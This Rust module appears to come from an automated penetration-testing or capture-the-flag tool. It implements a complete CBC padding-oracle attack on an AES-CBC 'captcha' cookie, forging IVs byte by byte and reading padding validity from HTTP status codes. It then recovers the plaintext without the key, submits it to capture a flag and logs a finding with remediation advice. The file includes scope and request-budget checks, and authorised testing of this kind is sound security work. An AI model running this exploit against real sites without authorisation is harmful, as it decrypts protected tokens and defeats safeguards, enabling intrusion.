//! CBC padding-oracle recovery.
//!
//! The CAPTCHA cookie is AES-CBC with an attacker-controlled IV. A wrong
//! padding returns a distinguishable response, so the IV bytes can be solved
//! byte-by-byte and the plaintext CAPTCHA recovered without the key.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::STANDARD;
use base64::Engine as _;
use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum PaddingOracleError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct PaddingOracleInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct PaddingOracleSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: PaddingOracleInput) -> Result<PaddingOracleSummary, PaddingOracleError> {
    let target = Url::parse(&input.target)
        .map_err(|error| PaddingOracleError::Setup(format!("{}: {error}", input.target)))?;
    if !scope_ok(&input.scope, &input.budget, &target).await? {
        return Ok(PaddingOracleSummary::default());
    }
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(6))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| PaddingOracleError::Setup(error.to_string()))?;
    let mut summary = PaddingOracleSummary::default();

    let response = client
        .get(target.clone())
        .send()
        .await
        .map_err(|error| PaddingOracleError::Setup(error.to_string()))?;
    let captcha_cookie = response
        .headers()
        .get_all(reqwest::header::SET_COOKIE)
        .iter()
        .filter_map(|value| value.to_str().ok())
        .filter_map(|value| value.split(';').next())
        .find_map(|pair| {
            let (name, value) = pair.split_once('=')?;
            (name.trim() == "captcha").then(|| value.trim().trim_matches('"').to_string())
        });
    let Some(cookie_value) = captcha_cookie else {
        summary
            .notes
            .push("no captcha cookie on the landing page".to_string());
        return Ok(summary);
    };
    let Ok(raw) = STANDARD.decode(&cookie_value) else {
        summary
            .notes
            .push("captcha cookie is not base64".to_string());
        return Ok(summary);
    };
    if raw.len() < 32 {
        summary
            .notes
            .push("captcha cookie is shorter than one AES block".to_string());
        return Ok(summary);
    }
    let original_iv: [u8; 16] = raw[..16].try_into().expect("16-byte IV");
    let ciphertext = raw[16..].to_vec();
    summary.attempted += 1;

    // States hold the recovered D(C) bytes for indices target+1..16.
    let mut states: Vec<Vec<u8>> = vec![Vec::new()];
    for pad in 1..=16_u8 {
        let target_index = 16 - pad as usize;
        let mut next: Vec<Vec<u8>> = Vec::new();
        for state in &states {
            for candidate in 0_u16..=255 {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let mut iv = [0_u8; 16];
                iv[target_index] = candidate as u8;
                for (offset, known) in state.iter().enumerate() {
                    let index = target_index + 1 + offset;
                    iv[index] = known ^ pad;
                }
                summary.attempted += 1;
                if !oracle(&client, &target, &iv, &ciphertext).await? {
                    continue;
                }
                let mut new_state = vec![(candidate as u8) ^ pad];
                new_state.extend_from_slice(state);
                if next.len() < 64 && !next.contains(&new_state) {
                    next.push(new_state);
                }
            }
        }
        if next.is_empty() {
            summary
                .notes
                .push(format!("padding oracle produced no candidate at pad {pad}"));
            return Ok(summary);
        }
        states = next;
    }

    for d_bytes in states {
        let mut plaintext = [0_u8; 16];
        for index in 0..16 {
            plaintext[index] = d_bytes[index] ^ original_iv[index];
        }
        let captcha: String = plaintext[..14].iter().map(|byte| *byte as char).collect();
        if !captcha
            .chars()
            .all(|character| character.is_ascii_uppercase() || character.is_ascii_digit())
        {
            continue;
        }
        let form = [
            ("username", "test"),
            ("captcha", captcha.as_str()),
            ("submit", "Create User"),
        ];
        let response = client
            .post(target.clone())
            .header(reqwest::header::COOKIE, format!("captcha={cookie_value}"))
            .form(&form)
            .send()
            .await;
        let Ok(response) = response else {
            continue;
        };
        summary.attempted += 1;
        let text = response.text().await.unwrap_or_default();
        let Some(flag) = dh_core::flag::find_flag(&text) else {
            continue;
        };
        let finding = create_finding(&input, &captcha, &flag)?;
        summary.flag = Some(flag);
        summary.finding_id = Some(finding);
        return Ok(summary);
    }
    summary
        .notes
        .push("padding oracle recovered no valid CAPTCHA".to_string());
    Ok(summary)
}

async fn oracle(
    client: &reqwest::Client,
    target: &Url,
    iv: &[u8; 16],
    ciphertext: &[u8],
) -> Result<bool, PaddingOracleError> {
    let mut raw = Vec::with_capacity(16 + ciphertext.len());
    raw.extend_from_slice(iv);
    raw.extend_from_slice(ciphertext);
    let cookie = STANDARD.encode(raw);
    let response = client
        .post(target.clone())
        .header(reqwest::header::COOKIE, format!("captcha={cookie}"))
        .form(&[
            ("username", "test"),
            ("captcha", "AAAA"),
            ("submit", "Create User"),
        ])
        .send()
        .await
        .map_err(|error| PaddingOracleError::Setup(error.to_string()))?;
    let status = response.status().as_u16();
    let body = response.text().await.unwrap_or_default();
    if std::env::var_os("DEADHAND_PADDING_DEBUG").is_some() {
        eprintln!(
            "[pad] cookie={cookie} status={status} body={}",
            body.chars().take(40).collect::<String>()
        );
    }
    // Invalid padding is the only branch that returns 200 ("Invalid padding").
    // Valid padding reaches the UTF-8 decode/captcha comparison, which can
    // yield either 403 (mismatch) or 500 (decoded bytes are not UTF-8).
    Ok(status != 200 || dh_core::flag::find_flag(&body).is_some())
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, PaddingOracleError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &PaddingOracleInput,
    captcha: &str,
    flag: &str,
) -> Result<FindingId, PaddingOracleError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| PaddingOracleError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: "CBC padding oracle on captcha cookie".to_string(),
        class: VulnClass::InformationDisclosure,
        cwe: Some("CWE-209".to_string()),
        endpoint_id: None,
        param: Some("captcha".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "The encryption oracle recovered the CAPTCHA plaintext {captcha} and the application returned the flag."
        )),
        remediation: Some(
            "Do not use unauthenticated CBC encryption with a padding oracle; use an AEAD construction and a constant-time error response."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "padding-oracle".to_string(),
        validated_by: Some("padding-oracle".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"captcha": captcha, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("padding-oracle-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "padding-oracle"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "padding-oracle",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
